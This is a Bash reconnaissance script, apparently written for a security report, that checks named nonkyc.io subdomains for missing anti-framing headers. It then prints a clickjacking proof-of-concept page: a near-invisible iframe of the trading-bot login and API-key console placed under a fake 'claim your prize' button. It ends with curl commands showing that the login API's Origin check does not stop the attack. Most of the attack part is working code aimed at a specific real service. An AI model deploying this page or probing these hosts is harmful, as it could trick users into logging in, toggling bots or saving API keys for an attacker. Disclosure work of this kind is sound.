#!/usr/bin/env bash
# nonkyc.io 反嵌头主机矩阵检查：X-Frame-Options / CSP frame-ancestors 缺失
# 用法: ./nonkyc_frame_headers.sh [host ...]   # 不带参数跑默认 10 台
# 注意: 必须 --noproxy '*' 直连；必须 GET（不要 HEAD）；/docs 需 -L 跟到 static/index.html
#       mm.nonkyc.io 精确 /login 会撞 Cloudflare 托管挑战(403)，用 /login/ 尾斜杠变体取 SPA

set -u
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'

if [ "$#" -gt 0 ]; then
  HOSTS=("$@")
else
  # 已实测：前 5 台缺反嵌头，后 5 台有防护（对照）
  HOSTS=(
    "https://mm.nonkyc.io/"                        # 缺  OhoTradingBot Angular SPA：登录/机器人启停/API key 配置
    "https://mm.nonkyc.io/login/"                  # 缺  同一 SPA 登录路由（尾斜杠变体，精确 /login 有 CF 挑战）
    "https://ios.nonkyc.io/"                       # 缺  React PWA shell
    "https://status.nonkyc.io/"                    # 缺  Vue3 状态页
    "https://tap.nonkyc.io/docs/static/index.html" # 缺  Swagger UI (TracCore)
    "https://nonkyc.io/login/"                     # 有  XFO SAMEORIGIN + frame-ancestors 'self'
    "https://api.nonkyc.io/api/v2/time"            # 有
    "https://mobileapi.nonkyc.io/openapi.json"     # 有
    "https://perp.nonkyc.io/"                      # 有  frame-ancestors 'none' + XFO DENY
    "https://tracking.nonkyc.io/"                  # 有  frame-ancestors + XFO SAMEORIGIN
  )
fi

for u in "${HOSTS[@]}"; do
  echo "================ $u"
  body="/tmp/frame_$(echo "$u" | md5sum | cut -c1-8).body"
  # -L: /docs -> /docs/static/index.html
  hdr=$(curl -sSL -m 25 --noproxy '*' -D - -o "$body" -A "$UA" "$u")
  echo "$hdr" | grep -iE '^HTTP/|^content-type:|^x-frame-options:|^content-security-policy:|^x-powered-by:|^server:'
  echo "----- bytes / title"
  wc -c < "$body" 2>/dev/null
  grep -oE '<title>[^<]*</title>' "$body" 2>/dev/null | head -1

  xfo=$(echo "$hdr" | grep -ic '^x-frame-options:')
  fa=$(echo "$hdr" | grep -i '^content-security-policy:' | grep -ic 'frame-ancestors')
  if [ "$xfo" -eq 0 ] && [ "$fa" -eq 0 ]; then
    echo ">>> VERDICT: 可嵌入（无 XFO 且 CSP 无 frame-ancestors）"
  else
    echo ">>> VERDICT: 有反嵌防护（XFO=$xfo, frame-ancestors=$fa）"
  fi
  echo
done

cat <<'HTML'
<!-- attack.html：放到验证者控制的任意 http/https origin（实验室可用 http://127.0.0.1:PORT，勿用 file://） -->
<!doctype html>
<html><head><meta charset="utf-8"><title>领取奖励</title></head>
<body style="margin:0;font-family:sans-serif">
  <iframe src="https://mm.nonkyc.io/"
          style="width:100%;height:100vh;opacity:0.02;position:absolute;top:0;left:0;border:0;z-index:10"></iframe>
  <!-- 或 <iframe src="https://status.nonkyc.io/" ...> / <iframe src="https://tap.nonkyc.io/docs/static/index.html" ...> -->
  <div style="position:relative;z-index:11;padding:40px">
    <h2>恭喜，您获得一次抽奖机会</h2>
    <!-- 按钮像素位置需与 iframe 内真实目标按钮对齐（mm：登录 / 启停机器人 / 保存 API key） -->
    <button style="position:absolute;top:320px;left:500px;width:200px;height:48px;background:#e4393c;color:#fff;border:0;font-size:18px;opacity:0.01">立即领取</button>
  </div>
</body></html>
HTML

cat <<'TXT'
【mmapi Origin 门禁为什么不阻断本链】
mmapi.nonkyc.io 只校验 Origin: https://mm.nonkyc.io（同库 39468 实测）。
被 iframe 嵌入后，请求由 mm 页面自身发出，Origin 恰等于该白名单值 ⇒ 放行。
对照复核（一发，别刷，桶约 7 次/1h）：
  curl -sk -D - -o /dev/null -X POST https://mmapi.nonkyc.io/api/user/login \
    -H 'Origin: https://mm.nonkyc.io' -H 'Content-Type: application/json' \
    --data '{"email":"nobody@example.invalid","password":"x"}'   # 预期进入业务逻辑（401/业务错误）
  # 把 Origin 换成 https://evil.example → 预期被边缘门禁拒绝（403/拦截页）
TXT